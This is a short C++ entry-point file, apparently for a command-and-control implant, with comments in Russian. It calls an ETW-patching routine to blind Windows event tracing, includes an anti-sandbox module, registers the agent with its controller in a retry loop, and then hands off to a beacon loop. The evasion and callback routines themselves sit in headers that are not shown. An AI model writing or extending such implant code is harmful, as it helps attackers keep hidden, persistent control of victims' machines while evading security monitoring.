#include "core/agent.h"
#include "core/AgentConfig.h"
#include "Utils/etw_patching.h"
#include "anti-sandbox/antisandbox.h"
int main() {

    etwpatching();
    AgentConfig cfg  = GetAgentConfig();
    TargetInfo  info = {};

    // Регистрируемся: выходим на ПЕРВОМ успехе, не копим провалы.
    // Транзиентный сбой одной попытки не должен убивать весь бикон.
    bool registered = false;
    for (int i = 0; i < 5; i++) {
        MyString id = RegisterAgent(info, cfg);
        if (!id.empty()) {
            registered = true;
            break;
        }
        Sleep(2000);
    }

    if (!registered) return 1;

    BeaconLoop(cfg);
    return 0;
}
